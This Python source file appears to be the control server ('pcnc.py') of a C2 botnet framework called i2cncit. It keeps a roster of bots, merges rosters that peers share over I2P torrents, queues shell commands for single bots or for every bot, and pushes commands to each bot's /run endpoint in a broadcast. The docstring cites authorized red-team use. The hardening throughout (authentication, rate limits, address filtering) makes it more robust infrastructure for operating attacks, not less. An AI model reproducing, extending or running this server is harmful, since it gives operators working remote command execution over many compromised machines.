#!/usr/bin/env python3
"""pcnc.py -- control server for the i2cncit C2 framework.

The server keeps a local bot roster (``bots.txt``), merges bot rosters that
peers publish through I2P shared torrents (``shared_bots/``) and hands shell
commands out to bots over HTTP.

Operational notes
-----------------
* Every control endpoint is authenticated with a shared secret (``C2_TOKEN``,
  sent as ``Authorization: Bearer ...`` or ``X-Auth-Token``).
* If no ``C2_TOKEN`` is configured the server binds to ``127.0.0.1`` only and
  refuses to expose control endpoints on a public interface. That keeps the
  tool usable on a single host without accidentally creating an open C2.
* Peer-supplied data is untrusted input: entries are validated before use,
  outbound requests are restricted to public HTTP targets, and every write is
  atomic so a crash cannot truncate the roster or the command file.
* Intended use: authorized red-team / research environments you own or have
  written permission to operate in. See ``SECURITY.md`` for the threat model.
"""

from __future__ import annotations

import hashlib
import hmac
import ipaddress
import json
import logging
import os
import re
import socket
import ssl
import threading
import time
from collections.abc import Iterable, Sequence
from concurrent.futures import ThreadPoolExecutor
from functools import wraps
from pathlib import Path
from typing import Any

import requests
from flask import Flask, jsonify, request

LOG = logging.getLogger("i2cncit.pcnc")

# --------------------------------------------------------------------------
# configuration
# --------------------------------------------------------------------------


def _env(name: str, default: str) -> str:
    value = os.environ.get(name)
    return value if value not in (None, "") else default


def _env_bool(name: str, default: bool) -> bool:
    value = os.environ.get(name)
    if value in (None, ""):
        return default
    return value.strip().lower() in {"1", "true", "yes", "on"}


def _env_int(name: str, default: int) -> int:
    value = os.environ.get(name, "").strip()
    try:
        return int(value)
    except ValueError:
        return default


BASE_DIR = Path(__file__).resolve().parent

SHARED_DIR = Path(_env("C2_SHARED_DIR", str(BASE_DIR / "shared_bots"))).resolve()
BOT_FILE = Path(_env("C2_BOT_FILE", str(BASE_DIR / "bots.txt"))).resolve()
COMMAND_FILE = Path(_env("C2_COMMAND_FILE", str(BASE_DIR / "commands.json"))).resolve()
MAGNET_FILE = Path(_env("C2_MAGNET_FILE", str(BASE_DIR / "magnet_links.txt"))).resolve()

HOST = _env("C2_HOST", "127.0.0.1")
PORT = _env_int("C2_PORT", 8080)
I2P_ROUTER = _env("C2_I2P_ROUTER", "http://127.0.0.1:7657").rstrip("/")
SYNC_INTERVAL = _env_int("C2_SYNC_INTERVAL", 60)

CMD_MAX_LEN = _env_int("C2_CMD_MAX_LEN", 4096)
BODY_MAX_BYTES = _env_int("C2_BODY_MAX_BYTES", 65536)
HTTP_TIMEOUT = _env_int("C2_HTTP_TIMEOUT", 5)
PING_WORKERS = _env_int("C2_PING_WORKERS", 16)
# Rolling-window limits (requests per minute, per client address).
COMMAND_RATE_LIMIT = _env_int("C2_RATE_COMMANDS", 20)
POLL_RATE_LIMIT = _env_int("C2_RATE_POLLS", 120)
MAX_BOT_ENTRIES = _env_int("C2_MAX_BOTS", 50000)
MAX_SHARED_FILE = _env_int("C2_MAX_SHARED_FILE", 2 * 1024 * 1024)
MAX_LINE = 512

# Outbound calls target peer-supplied endpoints, so the scheme is pinned to
# plain HTTP and the port must be one of these (the agent listens on 80).
ALLOWED_PORTS = frozenset(
    int(p) for p in _env("C2_ALLOWED_PORTS", "80,8080").split(",") if p.strip()
)
ALLOW_PRIVATE_TARGETS = _env_bool("C2_ALLOW_PRIVATE_TARGETS", False)
# Agents may register the address the C2 sees them from; disable when the C2
# sits behind a proxy that rewrites the socket peer.
AUTO_REGISTER_REMOTE_ADDR = _env_bool("C2_REGISTER_REMOTE_ADDR", True)

# Command store key meaning "every known bot".
BROADCAST_KEY = "*"

STORE_VERSION = 2

# --------------------------------------------------------------------------
# validation helpers
# --------------------------------------------------------------------------

# Bot identifiers are printed by the agent as "<hostname>_<mac suffix>" and are
# also plain IPs / hostnames merged from peer rosters.
IDENTIFIER_RE = re.compile(r"^[A-Za-z0-9_][A-Za-z0-9_.:\-]{0,254}$")
# Anything used to build an outbound URL must look like a host[:port].
HOST_RE = re.compile(r"^[A-Za-z0-9_]([A-Za-z0-9_.\-]{0,251}[A-Za-z0-9_])?$")

# Metadata services of the common cloud providers.
_METADATA_IPS = frozenset(
    ipaddress.ip_address(ip)
    for ip in ("169.254.169.254", "169.254.170.2", "100.100.100.200", "192.0.0.192")
)


class ValidationError(ValueError):
    """Raised when operator/peer supplied data fails validation."""


def normalize_identifier(value: Any, what: str = "identifier") -> str:
    """Return a cleaned bot identifier, or raise :class:`ValidationError`."""
    if not isinstance(value, str):
        raise ValidationError(f"{what} must be a string")
    cleaned = value.strip()
    if not cleaned:
        raise ValidationError(f"{what} must not be empty")
    if len(cleaned) > 255:
        raise ValidationError(f"{what} is too long")
    if "\x00" in cleaned or "\r" in cleaned or "\n" in cleaned:
        raise ValidationError(f"{what} contains control characters")
    if not IDENTIFIER_RE.match(cleaned):
        raise ValidationError(f"{what} contains unsupported characters")
    return cleaned


def normalize_command(value: Any) -> str:
    """Return a cleaned command string, or raise :class:`ValidationError`."""
    if not isinstance(value, str):
        raise ValidationError("cmd must be a string")
    if not value.strip():
        raise ValidationError("cmd must not be empty")
    if "\x00" in value:
        raise ValidationError("cmd must not contain NUL bytes")
    if len(value) > CMD_MAX_LEN:
        raise ValidationError(f"cmd exceeds {CMD_MAX_LEN} bytes")
    return value


def _ip_is_forbidden(candidate: ipaddress._BaseAddress) -> bool:
    """True when an address must never be contacted by the server."""
    if (
        isinstance(candidate, ipaddress.IPv6Address)
        and candidate.ipv4_mapped is not None
    ):
        candidate = candidate.ipv4_mapped
    if candidate in _METADATA_IPS:
        return True
    if (
        candidate.is_loopback
        or candidate.is_private
        or candidate.is_link_local
        or candidate.is_multicast
        or candidate.is_reserved
        or candidate.is_unspecified
    ):
        return True
    return not candidate.is_global


def target_is_allowed(host: str) -> bool:
    """True when ``host`` may be contacted.

    Roster entries come from peers over I2P, so an entry may point at a cloud
    metadata service or an internal host. Those are refused by default and can
    be allowed with ``C2_ALLOW_PRIVATE_TARGETS=1``.
    """
    try:
        literal = ipaddress.ip_address(host)
    except ValueError:
        literal = None
    if literal is not None:
        return ALLOW_PRIVATE_TARGETS or not _ip_is_forbidden(literal)
    try:
        infos = socket.getaddrinfo(host, "http", proto=socket.IPPROTO_TCP)
    except (socket.gaierror, OSError):
        return False
    if not infos:
        return False
    for info in infos:
        try:
            addr = ipaddress.ip_address(info[4][0])
        except ValueError:
            return False
        if not ALLOW_PRIVATE_TARGETS and _ip_is_forbidden(addr):
            LOG.debug("Refusing %s: resolves to non-public address %s", host, addr)
            return False
    return True


def split_host_port(value: str) -> tuple[str | None, int | None]:
    """Split ``host[:port]`` / ``[v6addr][:port]`` into its parts."""
    if value.startswith("["):
        end = value.find("]")
        if end < 0:
            return None, None
        host = value[1:end]
        rest = value[end + 1 :]
        if not rest:
            return host, 80
        if rest.startswith(":"):
            try:
                return host, int(rest[1:])
            except ValueError:
                return None, None
        return None, None
    if value.count(":") > 1:  # bare IPv6 literal, no port
        try:
            ipaddress.IPv6Address(value)
        except ValueError:
            return None, None
        return value, 80
    host, sep, port_text = value.partition(":")
    if not sep:
        return host, 80
    if not port_text.isdigit():
        return None, None
    port = int(port_text)
    if not 1 <= port <= 65535:
        return None, None
    return host, port


def build_target_url(entry: str, path: str = "/ping") -> str | None:
    """Build ``http://<entry><path>`` or ``None`` if the entry is not allowed."""
    cleaned = entry.strip().strip("[]")
    if not cleaned or len(cleaned) > 253:
        return None
    if "://" in cleaned or "@" in cleaned or "/" in cleaned or " " in cleaned:
        return None
    host, port = split_host_port(cleaned)
    if not host or port is None:
        return None
    if not HOST_RE.match(host):
        return None
    if port not in ALLOWED_PORTS or not target_is_allowed(host):
        return None
    return f"http://{host}:{port}{path}"


# --------------------------------------------------------------------------
# file helpers
# --------------------------------------------------------------------------

_STORE_LOCK = threading.RLock()
_BOTS_LOCK = threading.RLock()
_WRITE_LOCKS: dict[Path, threading.Lock] = {}
_WRITE_LOCKS_GUARD = threading.Lock()


def _write_lock_for(path: Path) -> threading.Lock:
    """One lock per target file so concurrent writers cannot interleave."""
    with _WRITE_LOCKS_GUARD:
        lock = _WRITE_LOCKS.get(path)
        if lock is None:
            lock = threading.Lock()
            _WRITE_LOCKS[path] = lock
        return lock


def atomic_write_text(path: Path, text: str) -> None:
    """Write ``text`` to ``path`` atomically (temp file + ``os.replace``)."""
    with _write_lock_for(path):
        tmp = path.with_name(f".{path.name}.{os.getpid()}.tmp")
        try:
            tmp.write_text(text, encoding="utf-8")
            os.replace(tmp, path)
        except OSError:
            try:
                tmp.unlink()
            except OSError:
                pass
            raise


def atomic_write_json(path: Path, payload: Any) -> None:
    atomic_write_text(path, json.dumps(payload, indent=2, sort_keys=True) + "\n")


def read_json(path: Path, what: str) -> Any:
    """Load JSON, returning ``None`` for missing, empty or malformed files."""
    try:
        text = path.read_text(encoding="utf-8")
    except FileNotFoundError:
        return None
    except OSError as exc:
        LOG.warning("Could not read %s (%s): %s", what, path.name, exc)
        return None
    if not text.strip():
        return None
    try:
        return json.loads(text)
    except ValueError as exc:
        LOG.warning("Ignoring malformed %s (%s): %s", what, path.name, exc)
        return None


def touch(path: Path, content: str) -> None:
    if path.exists():
        return
    try:
        atomic_write_text(path, content)
    except OSError as exc:
        LOG.error("Could not initialise %s: %s", path.name, exc)


def _iter_lines(path: Path) -> Iterable[str]:
    """Yield sanitized lines from a roster file, skipping comments and blobs."""
    try:
        if not path.is_file():
            return
        if path.stat().st_size > MAX_SHARED_FILE:
            LOG.warning("Skipping oversized roster file: %s", path.name)
            return
    except OSError:
        return
    try:
        with path.open("r", encoding="utf-8", errors="replace") as handle:
            for raw in handle:
                if len(raw) > MAX_LINE:
                    continue
                line = raw.strip()
                if line and not line.startswith("#"):
                    yield line
    except OSError as exc:
        LOG.debug("Could not read %s: %s", path.name, exc)


def iter_shared_files() -> list[Path]:
    """Peer shared roster files, skipping partial and hidden files."""
    try:
        entries = sorted(SHARED_DIR.iterdir())
    except OSError as exc:
        LOG.debug("Could not list %s: %s", SHARED_DIR.name, exc)
        return []
    files: list[Path] = []
    for entry in entries:
        try:
            if not entry.is_file():
                continue
            if entry.name.startswith(".") or entry.suffix in {".part", ".tmp"}:
                continue
        except OSError:
            continue
        files.append(entry)
    return files


def read_bot_file() -> set:
    return {line for line in _iter_lines(BOT_FILE) if IDENTIFIER_RE.match(line)}


def load_all_bots() -> list[str]:
    """Merged, de-duplicated roster: local ``bots.txt`` + peer shared files."""
    bots = read_bot_file()
    for path in iter_shared_files():
        bots.update(line for line in _iter_lines(path) if IDENTIFIER_RE.match(line))
    if len(bots) > MAX_BOT_ENTRIES:
        LOG.warning(
            "Roster truncated to %d entries (had %d)", MAX_BOT_ENTRIES, len(bots)
        )
        bots = set(sorted(bots)[:MAX_BOT_ENTRIES])
    return sorted(bots)


def persist_bots(bots: Sequence[str]) -> bool:
    """Write the merged roster to ``bots.txt``. True when the file changed."""
    cleaned = sorted({b for b in bots if IDENTIFIER_RE.match(b)})
    if cleaned == sorted(read_bot_file()):
        return False
    try:
        atomic_write_text(BOT_FILE, "".join(f"{b}\n" for b in cleaned))
        return True
    except OSError as exc:
        LOG.error("Could not write %s: %s", BOT_FILE.name, exc)
        return False


def validated_addr(value: Any) -> str | None:
    """Format-check a ``host[:port]`` roster address and its port allowlist.

    Whether an address may be *dialed* is a separate, global decision made by
    ``build_target_url``; this only keeps junk out of the roster.
    """
    if not isinstance(value, str) or not value.strip():
        return None
    try:
        cleaned = normalize_identifier(value, "addr")
    except ValidationError:
        return None
    host, port = split_host_port(cleaned)
    if not host or port is None or port not in ALLOWED_PORTS:
        return None
    return cleaned


def registration_address(body: dict[str, Any]) -> str | None:
    """Best address for a self-registered bot.

    The socket peer is used as the host because that is the address this C2 can
    actually reach, and the port comes from the agent's report of where it
    listens. Operators behind a reverse proxy should set
    ``C2_REGISTER_REMOTE_ADDR=0`` and pass an explicit ``addr`` instead.
    """
    if not AUTO_REGISTER_REMOTE_ADDR:
        return validated_addr(body.get("addr"))

    host = (request.remote_addr or "").strip()
    if not host:
        return None

    port = 80
    reported = body.get("addr")
    if isinstance(reported, str) and ":" in reported:
        try:
            _, parsed = split_host_port(normalize_identifier(reported, "addr"))
        except ValidationError:
            parsed = None
        if parsed in ALLOWED_PORTS:
            port = parsed
    if ":" in host and not host.startswith("["):  # bare IPv6 literal
        host = f"[{host}]"
    return host if port == 80 else f"{host}:{port}"


def register_bot(bot_id: str, addr: str | None = None) -> None:
    """Add a self-registered bot identifier (and optionally its address)."""
    entries = {bot_id}
    dialable = validated_addr(addr) if addr else None
    if dialable:
        entries.add(dialable)
    with _BOTS_LOCK:
        persist_bots(sorted(read_bot_file() | entries))


# --------------------------------------------------------------------------
# command store
# --------------------------------------------------------------------------


def _default_store() -> dict[str, Any]:
    return {"version": STORE_VERSION, "commands": {}, "seq": {}}


def load_store() -> dict[str, Any]:
    """Load the command store, migrating the legacy flat ``{id: cmd}`` form."""
    raw = read_json(COMMAND_FILE, "command store")
    if not isinstance(raw, dict):
        return _default_store()
    commands = raw.get("commands")
    seq = raw.get("seq")
    if not isinstance(commands, dict) or not isinstance(seq, dict):
        # Legacy file (or garbage): every value key is treated as botid -> cmd.
        commands = {k: v for k, v in raw.items() if isinstance(v, str)}
        seq = {}
    clean_commands = {str(k): str(v) for k, v in commands.items() if isinstance(v, str)}
    clean_seq = {
        str(k): int(v)
        for k, v in seq.items()
        if isinstance(v, int) and not isinstance(v, bool)
    }
    return {"version": STORE_VERSION, "commands": clean_commands, "seq": clean_seq}


def save_store(store: dict[str, Any]) -> None:
    atomic_write_json(COMMAND_FILE, store)


def set_command(target: str, cmd: str) -> int:
    """Queue ``cmd`` for ``target`` (a botid or ``*``) and return the new seq."""
    with _STORE_LOCK:
        store = load_store()
        store["commands"][target] = cmd
        store["seq"][target] = int(store["seq"].get(target, 0)) + 1
        save_store(store)
        return store["seq"][target]


def clear_command(target: str) -> bool:
    """Drop a queued command. True when something was removed."""
    with _STORE_LOCK:
        store = load_store()
        if store["commands"].pop(target, None) is None:
            return False
        save_store(store)
        return True


def lookup_command(bot_id: str) -> tuple[str, str, int]:
    """Return ``(cmd, owner_key, seq)`` for a bot, honouring the broadcast key."""
    with _STORE_LOCK:
        store = load_store()
    for key in (bot_id, BROADCAST_KEY):
        if key in store["commands"]:
            return store["commands"][key], key, int(store["seq"].get(key, 0))
    return "", "", 0


def queued_commands() -> dict[str, Any]:
    with _STORE_LOCK:
        store = load_store()
    return {
        "pending_bots": sorted(store["commands"]),
        "broadcast": BROADCAST_KEY in store["commands"],
        "total": len(store["commands"]),
    }


# --------------------------------------------------------------------------
# HTTP plumbing
# --------------------------------------------------------------------------

_local = threading.local()


def session() -> requests.Session:
    """One session per thread: connection pools must not be shared."""

    sess = getattr(_local, "session", None)
    if sess is None:
        sess = requests.Session()
        _local.session = sess
    return sess


def load_token() -> str:
    token = os.environ.get("C2_TOKEN", "").strip()
    if not token:
        token_file = os.environ.get("C2_TOKEN_FILE", "").strip()
        if token_file:
            try:
                token = Path(token_file).read_text(encoding="utf-8").strip()
            except OSError as exc:
                LOG.error("Could not read C2_TOKEN_FILE: %s", exc)
    return token


TOKEN = load_token()


def _digest(value: str) -> str:
    return hashlib.sha256(value.encode("utf-8", "replace")).hexdigest()


def authed() -> bool:
    """True when the request carries a valid token (or auth is disabled)."""
    if not TOKEN:
        return True
    supplied = request.headers.get("X-Auth-Token", "").strip()
    header = request.headers.get("Authorization", "")
    if header[:7].lower() == "bearer ":
        supplied = header[7:].strip()
    if not supplied:
        return False
    return hmac.compare_digest(_digest(supplied), _digest(TOKEN))


def require_auth(view):
    @wraps(view)
    def wrapper(*args, **kwargs):
        if not authed():
            LOG.warning("Rejected unauthenticated %s %s", request.method, request.path)
            return jsonify({"error": "unauthorized"}), 401
        return view(*args, **kwargs)

    return wrapper


def auth_headers() -> dict[str, str]:
    return {"X-Auth-Token": TOKEN} if TOKEN else {}


class RateLimiter:
    """Rolling-window limiter with a hard entry cap (DoS hardening)."""

    def __init__(self, limit: int, window: float, max_keys: int = 4096):
        self.limit = limit
        self.window = window
        self.max_keys = max_keys
        self._hits: dict[tuple[str, str], list[float]] = {}
        self._lock = threading.Lock()

    def _evict(self) -> None:
        if len(self._hits) <= self.max_keys:
            return
        ordered = sorted(self._hits, key=lambda k: max(self._hits[k], default=0.0))
        for key in ordered[: self.max_keys // 2]:
            del self._hits[key]

    def reset(self) -> None:
        """Forget every tracked client (used between test cases)."""
        with self._lock:
            self._hits.clear()

    def allow(self, bucket: str, key: str) -> bool:
        now = time.monotonic()
        cache_key = (bucket, key[:64])
        with self._lock:
            hits = [
                ts for ts in self._hits.get(cache_key, ()) if now - ts < self.window
            ]
            if len(hits) >= self.limit:
                self._hits[cache_key] = hits
                self._evict()
                return False
            hits.append(now)
            self._hits[cache_key] = hits
            self._evict()
            return True


COMMAND_LIMIT = RateLimiter(limit=COMMAND_RATE_LIMIT, window=60.0)
POLL_LIMIT = RateLimiter(limit=POLL_RATE_LIMIT, window=60.0)


def rate_limited(limiter: RateLimiter, bucket: str):
    def decorator(view):
        @wraps(view)
        def wrapper(*args, **kwargs):
            if not limiter.allow(bucket, request.remote_addr or "unknown"):
                response = jsonify({"error": "rate limited"})
                response.status_code = 429
                # Tell a well behaved agent when to come back: one full window.
                response.headers["Retry-After"] = str(int(limiter.window))
                return response
            return view(*args, **kwargs)

        return wrapper

    return decorator


def json_body() -> dict[str, Any]:
    """Parsed JSON body or an empty dict. Never raises on bad input."""
    body = request.get_json(silent=True)
    return body if isinstance(body, dict) else {}


# --------------------------------------------------------------------------
# outbound bot calls
# --------------------------------------------------------------------------


def call_bot(
    entry: str, path: str, payload: dict[str, Any] | None = None
) -> tuple[bool, str]:
    """Call a bot endpoint. Returns ``(ok, detail)``.

    Peer supplied endpoint strings are validated here: the host must look like
    a host, resolve to public addresses only, and the port must be allowlisted.
    """
    url = build_target_url(entry, path)
    if url is None:
        LOG.debug("Refusing outbound %s to %s", path, entry)
        return False, "target not allowed"
    try:
        if payload is None:
            response = session().get(url, timeout=HTTP_TIMEOUT, headers=auth_headers())
        else:
            response = session().post(
                url, json=payload, timeout=HTTP_TIMEOUT, headers=auth_headers()
            )
    except requests.RequestException as exc:
        return False, f"{type(exc).__name__}"
    return response.status_code == 200, f"HTTP {response.status_code}"


def ping_bot(entry: str) -> str | None:
    ok, _ = call_bot(entry, "/ping")
    return entry if ok else None


def scan_bots() -> list[str]:
    """Ping the whole roster concurrently instead of serially."""
    bots = load_all_bots()
    if not bots:
        return []
    with ThreadPoolExecutor(max_workers=PING_WORKERS) as pool:
        return sorted(entry for entry in pool.map(ping_bot, bots) if entry is not None)


# --------------------------------------------------------------------------
# I2P / i2psnark
# --------------------------------------------------------------------------

ADDED_MAGNETS = set()


def i2p_available() -> bool:
    try:
        return session().get(f"{I2P_ROUTER}/", timeout=HTTP_TIMEOUT).status_code == 200
    except requests.RequestException:
        return False


def parse_magnets() -> list[str]:
    if not MAGNET_FILE.exists():
        return []
    magnets: list[str] = []
    for line in _iter_lines(MAGNET_FILE):
        if (
            line.lower().startswith("magnet:")
            and len(line) <= 2048
            and line not in magnets
        ):
            magnets.append(line)
    return magnets


def start_i2p_torrents() -> None:
    magnets = parse_magnets()
    if not magnets:
        LOG.info("No magnet links in %s: skipping torrent sharing.", MAGNET_FILE.name)
        return
    for magnet in magnets:
        if magnet in ADDED_MAGNETS:
            continue
        try:
            response = session().post(
                f"{I2P_ROUTER}/i2psnark/",
                data={"action": "Add Torrent", "magnet": magnet},
                timeout=15,
            )
        except requests.RequestException:
            LOG.warning("Could not reach i2psnark for magnet: %s", magnet)
            continue
        if response.status_code < 300:
            ADDED_MAGNETS.add(magnet)
            LOG.info("Added torrent: %s", magnet)
        else:
            LOG.warning("i2psnark rejected magnet (HTTP %s)", response.status_code)


def sync_shared_bots() -> None:
    """Background loop: refresh the roster, rewriting only when it changes."""
    while True:
        try:
            bots = load_all_bots()
            if persist_bots(bots):
                LOG.info("Roster updated: %d bots", len(bots))
        except Exception:  # keep the sync loop alive
            LOG.exception("Roster sync failed")
        time.sleep(SYNC_INTERVAL)


# --------------------------------------------------------------------------
# HTTP app
# --------------------------------------------------------------------------

app = Flask(__name__)
# Peer supplied command text is small; reject oversized bodies outright.
app.config["MAX_CONTENT_LENGTH"] = BODY_MAX_BYTES


@app.after_request
def _security_headers(response):
    response.headers.setdefault("X-Content-Type-Options", "nosniff")
    response.headers.setdefault("X-Frame-Options", "DENY")
    response.headers.setdefault("Referrer-Policy", "no-referrer")
    response.headers.setdefault("Cache-Control", "no-store")
    response.headers.setdefault("Content-Security-Policy", "default-src 'none'")
    return response


def _api_error(error):
    code = getattr(error, "code", 500)
    name = "internal error" if code >= 500 else (error.name or "error")
    if code >= 500:
        LOG.error("Unhandled error: %s", error)
    return jsonify({"error": name}), code


for _code in (400, 404, 405, 413, 429, 500):
    app.register_error_handler(_code, _api_error)


@app.route("/")
def index():
    return jsonify(
        {
            "service": "i2cncit-pcnc",
            "auth_required": bool(TOKEN),
            "store_version": STORE_VERSION,
        }
    )


@app.route("/check")
@require_auth
def check():
    return jsonify(
        {
            "i2p_ok": i2p_available(),
            "magnet_file_found": MAGNET_FILE.exists(),
            "magnet_links": len(parse_magnets()),
            "shared_bots_folder": SHARED_DIR.exists(),
            "bots_total": len(load_all_bots()),
            "auth_required": bool(TOKEN),
        }
    )


@app.route("/bots")
@require_auth
def bots():
    return jsonify(load_all_bots())


@app.route("/heartbeat")
@require_auth
@rate_limited(POLL_LIMIT, "heartbeat")
def heartbeat_route():
    alive = scan_bots()
    return jsonify({"alive": alive, "count": len(alive)})


@app.route("/getcmd/<botid>")
@require_auth
@rate_limited(POLL_LIMIT, "getcmd")
def get_cmd(botid: str):
    try:
        bot_id = normalize_identifier(botid, "botid")
    except ValidationError as exc:
        return jsonify({"error": str(exc)}), 400
    cmd, owner, seq = lookup_command(bot_id)
    return jsonify(
        {"botid": bot_id, "cmd": cmd, "owner": owner, "id": f"{owner}:{seq}"}
    )


@app.route("/register", methods=["POST"])
@require_auth
@rate_limited(POLL_LIMIT, "register")
def register_route():
    body = json_body()
    try:
        bot_id = normalize_identifier(body.get("botid"), "botid")
    except ValidationError as exc:
        return jsonify({"error": str(exc)}), 400

    addr = registration_address(body)
    register_bot(bot_id, addr)
    return jsonify({"status": "registered", "botid": bot_id, "addr": addr})


@app.route("/sendcmd", methods=["POST"])
@require_auth
@rate_limited(COMMAND_LIMIT, "sendcmd")
def send_cmd():
    body = json_body()
    try:
        bot_id = normalize_identifier(body.get("botid"), "botid")
        cmd = normalize_command(body.get("cmd"))
    except ValidationError as exc:
        return jsonify({"error": str(exc)}), 400
    set_command(bot_id, cmd)
    return jsonify({"status": "Command set.", "botid": bot_id})


@app.route("/runall", methods=["POST"])
@require_auth
@rate_limited(COMMAND_LIMIT, "runall")
def runall():
    try:
        cmd = normalize_command(json_body().get("cmd"))
    except ValidationError as exc:
        return jsonify({"error": str(exc)}), 400
    set_command(BROADCAST_KEY, cmd)
    return jsonify({"status": "Broadcast command queued.", "broadcast": BROADCAST_KEY})


@app.route("/broadcast", methods=["POST"])
@require_auth
@rate_limited(COMMAND_LIMIT, "broadcast")
def broadcast_cmd():
    try:
        cmd = normalize_command(json_body().get("cmd"))
    except ValidationError as exc:
        return jsonify({"error": str(exc)}), 400
    bots = load_all_bots()
    failures: list[str] = []
    with ThreadPoolExecutor(max_workers=PING_WORKERS) as pool:
        for entry, (ok, detail) in zip(
            bots, pool.map(lambda b: call_bot(b, "/run", {"cmd": cmd}), bots)
        ):
            if not ok:
                failures.append(f"{entry} ({detail})")
    for failure in failures:
        LOG.warning("Broadcast failed: %s", failure)
    return jsonify(
        {"sent": len(bots) - len(failures), "total": len(bots), "failed": failures}
    )


@app.route("/clearcmd", methods=["POST"])
@require_auth
@rate_limited(COMMAND_LIMIT, "clearcmd")
def clear_cmd():
    body = json_body()
    target = body.get("botid") or BROADCAST_KEY
    # ``*`` clears the broadcast queue; anything else is a bot identifier.
    if target != BROADCAST_KEY:
        try:
            target = normalize_identifier(target, "botid")
        except ValidationError as exc:
            return jsonify({"error": str(exc)}), 400
    return jsonify({"cleared": clear_command(target), "target": target})


@app.route("/queue")
@require_auth
def queue():
    return jsonify(queued_commands())


# --------------------------------------------------------------------------
# start-up
# --------------------------------------------------------------------------


def resolve_bind_address(host: str) -> str:
    """Never expose control endpoints publicly unless a token is configured."""
    if (
        host in {"", "0.0.0.0", "::"}
        and not TOKEN
        and not _env_bool("C2_ALLOW_INSECURE", False)
    ):
        LOG.warning(
            "No C2_TOKEN configured: refusing to bind to %s. Use C2_HOST=127.0.0.1 for "
            "local-only use, set C2_TOKEN, or set C2_ALLOW_INSECURE=1 to override.",
            host,
        )
        return "127.0.0.1"
    return host


def tls_context() -> ssl.SSLContext | None:
    cert = os.environ.get("C2_TLS_CERT", "").strip()
    key = os.environ.get("C2_TLS_KEY", "").strip()
    if not cert and not key:
        return None
    if not cert or not key:
        LOG.error("C2_TLS_CERT and C2_TLS_KEY must be set together; using plain HTTP.")
        return None
    try:
        context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        context.minimum_version = ssl.TLSVersion.TLSv1_2
        context.load_cert_chain(certfile=cert, keyfile=key)
    except (OSError, ssl.SSLError) as exc:
        LOG.error("Could not load TLS material (%s); using plain HTTP.", exc)
        return None
    LOG.info("TLS enabled via C2_TLS_CERT/C2_TLS_KEY.")
    return context


def init_state() -> None:
    try:
        SHARED_DIR.mkdir(parents=True, exist_ok=True)
    except OSError as exc:
        LOG.error("Could not create %s: %s", SHARED_DIR.name, exc)
    touch(BOT_FILE, "")
    touch(COMMAND_FILE, "{}\n")
    touch(
        MAGNET_FILE,
        "# One magnet link per line. Shared .txt rosters land in shared_bots/.\n",
    )


def configure_logging() -> None:
    logging.basicConfig(
        level=getattr(logging, _env("C2_LOG_LEVEL", "INFO").upper(), logging.INFO),
        format="%(asctime)s %(levelname)-8s %(name)s: %(message)s",
    )


def run() -> None:
    configure_logging()
    init_state()
    if TOKEN:
        LOG.info("C2_TOKEN configured: control endpoints require authentication.")
    else:
        LOG.warning("C2_TOKEN is not set: control endpoints are unauthenticated.")
    LOG.info("Checking I2P router at %s ...", I2P_ROUTER)
    if not i2p_available():
        LOG.warning("I2P router unreachable; continuing without torrent sharing.")
    start_i2p_torrents()
    threading.Thread(target=sync_shared_bots, daemon=True).start()

    scheme = "https" if tls_context() else "http"
    if scheme == "http":
        LOG.warning("Plain HTTP: set C2_TLS_CERT/C2_TLS_KEY or front the C2 with TLS.")
    bind = resolve_bind_address(HOST)
    LOG.info("C2 running on %s://%s:%s", scheme, bind, PORT)
    app.run(
        host=bind, port=PORT, ssl_context=tls_context() if scheme == "https" else None
    )


if __name__ == "__main__":
    run()
